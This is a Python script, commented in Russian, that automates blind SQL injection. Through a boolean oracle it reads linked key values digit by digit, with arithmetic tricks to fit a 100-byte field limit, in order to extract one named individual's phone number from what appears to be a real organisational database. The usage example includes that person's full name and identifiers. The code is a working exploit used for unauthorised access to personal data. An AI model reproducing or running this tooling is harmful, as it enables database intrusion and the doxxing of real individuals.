"""Телефон через цепочку связей: TNS11001 (CNOSITEL) по ключу NNS04001/NNS11001.

Прямая проба TNS11001 по CUNP для буквенного УНП бессмысленна: CUNP в этой
таблице числовой, а УНП вида CE6189161 в строку не попадает. Реальная связь
идёт через ключи NNS*: TNS04001/TNS04004/TNS04005 хранят NNS04001 или
NNS11001, а TNS11001 ссылается на то же значение.

Чтение ключа: если выражение с ASCII(SUBSTR(...)) не помещается в лимит поля
(100 B), ключ читается арифметически — MOD(TRUNC(expr/10^n),10) — это короче
на 20-30 B и укладывается в якорную форму.

Пример:
    python3 phone_chain.py --unp CE6189161 --cln 7082073A002PB7 \
        --fio "Мистечко Владислав Павлович" --budget 420
"""
import json
import os
import sys
import time
from concurrent.futures import ThreadPoolExecutor

sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
import person_all as pa  # noqa: E402
import phone_probe as pp  # noqa: E402

ROOT = pa.ROOT
LOGPATH = os.path.join(ROOT, 'data', 'grp', 'phone_chain.log')
OUTPATH = os.path.join(ROOT, 'data', 'grp', 'phone_chain.json')

UNP = pa.UNP
FIO = pa.FIO
CLN = pa.CLN

# (таблица-источник, её колонка-ключ, ключ поиска, колонка цели, колонка связи)
CHAINS = [
    ('TNS04001', 'NNS04001', 'CLN', 'TNS11001', 'CNOSITEL', 'NNS04001'),
    ('TNS04004', 'NNS04001', 'CLN', 'TNS11001', 'CNOSITEL', 'NNS04001'),
    ('TNS04005', 'NNS11001', 'CLN', 'TNS11001', 'CNOSITEL', 'NNS11001'),
]


def log(msg):
    with open(LOGPATH, 'a', encoding='utf-8') as fh:
        fh.write('%s  %s\n' % (time.strftime('%H:%M:%S'), msg))
        fh.flush()
    print(msg, flush=True)


def read_number(expr):
    """Числовой ключ: сначала посимвольно, при нехватке места — арифметически."""
    sign = ''
    sign_cond = 'SIGN(%s)=-1' % expr
    if pp.fits(sign_cond) and pp.oracle(sign_cond):
        sign = '-'
    if pp.fits('ASCII(SUBSTR(%s,1))BETWEEN 48 AND 57' % expr):
        value = pp.read_value(expr, ThreadPoolExecutor(max_workers=10))
        if value.strip():
            return value.strip()
    digits = []
    for pos in range(1, 12):
        div = 10 ** (pos - 1)
        found = None
        for d in range(10):
            eq = 'MOD(TRUNC(ABS(%s)/%d),10)=%d' % (expr, div, d)
            if pp.fits(eq) and pp.oracle(eq):
                found = d
                break
        if found is None:
            break
        digits.append(found)
        if len(digits) == 10 and found == 0:
            break
    if not digits:
        return ''
    # цифры читались с конца — разворачиваем
    return sign + ''.join(str(d) for d in reversed(digits))


def main():
    global UNP, FIO, CLN, OUTPATH
    budget = 420.0
    args = sys.argv[1:]
    for i, arg in enumerate(args):
        if arg == '--unp' and i + 1 < len(args):
            UNP = args[i + 1]
        elif arg == '--fio' and i + 1 < len(args):
            FIO = args[i + 1]
        elif arg == '--cln' and i + 1 < len(args):
            CLN = args[i + 1]
        elif arg == '--budget' and i + 1 < len(args):
            budget = float(args[i + 1])
        elif arg == '--out' and i + 1 < len(args):
            OUTPATH = args[i + 1]
    pa.UNP, pa.FIO, pa.CLN = UNP, FIO, CLN
    pp.UNP, pp.FIO, pp.CLN = UNP, FIO, CLN
    pa.DEADLINE[0] = time.time() + budget
    started = time.time()

    log('субъект %s / %s' % (UNP, FIO))
    results = []
    for src, src_col, src_key, tgt, tgt_col, link in CHAINS:
        if pa.out_of_time():
            log('  время вышло')
            break
        key = "%s='%s'" % (src_key, CLN)
        expr = '(SELECT MIN(%s) FROM %s WHERE %s)' % (src_col, src, key)
        if not pp.fits('LENGTH(%s)BETWEEN 1 AND 999' % expr):
            log('  %s.%s [%s] — выражение не помещается' % (src, src_col, key))
            continue
        if not pp.oracle('LENGTH(%s)BETWEEN 1 AND 999' % expr):
            log('  %s.%s [%s] → нет строки' % (src, src_col, key))
            continue
        link_value = read_number(expr)
        log('  %s.%s [%s] = %r' % (src, src_col, key, link_value))
        if not link_value:
            continue
        tgt_key = '%s=%s' % (link, link_value)
        tgt_expr = '(SELECT MIN(%s) FROM %s WHERE %s)' % (tgt_col, tgt, tgt_key)
        probe = 'LENGTH(%s)BETWEEN 1 AND 999' % tgt_expr
        if not pp.fits(probe):
            log('  %s.%s [%s] — выражение не помещается' % (tgt, tgt_col, tgt_key))
            continue
        if not pp.oracle(probe):
            log('  %s.%s [%s] → нет значения' % (tgt, tgt_col, tgt_key))
            continue
        # значение читаем без MIN, если строка ровно одна
        count_expr = '(SELECT COUNT(*) FROM %s WHERE %s)' % (tgt, tgt_key)
        one = False
        if pp.fits('%s=1' % count_expr):
            one = pp.oracle('%s=1' % count_expr)
        read_expr = '(SELECT %s FROM %s WHERE %s)' % (tgt_col, tgt, tgt_key) if one else tgt_expr
        if not pp.fits('ASCII(SUBSTR(%s,1))BETWEEN 48 AND 57' % read_expr):
            log('  %s.%s [%s] — значение не помещается в лимит поля' % (tgt, tgt_col, tgt_key))
            continue
        value = pp.read_value(read_expr, ThreadPoolExecutor(max_workers=10))
        log('  ЗНАЧЕНИЕ %s.%s [%s] = %r' % (tgt, tgt_col, tgt_key, value))
        results.append({'table': tgt, 'column': tgt_col, 'link': link,
                        'link_value': link_value, 'value': value})

    doc = {
        'generatedAt': time.strftime('%Y-%m-%dT%H:%M:%SZ', time.gmtime()),
        'subject': {'unp': UNP, 'fio': FIO, 'cln': CLN},
        'hits': results,
        'requests': pa.STATS['requests'],
        'seconds': round(time.time() - started, 1),
    }
    with open(OUTPATH, 'w', encoding='utf-8') as fh:
        json.dump(doc, fh, ensure_ascii=False, indent=1)
    log('итого: попаданий %d, запросов %d, время %.1f s → %s'
        % (len(results), pa.STATS['requests'], doc['seconds'], OUTPATH))


if __name__ == '__main__':
    main()
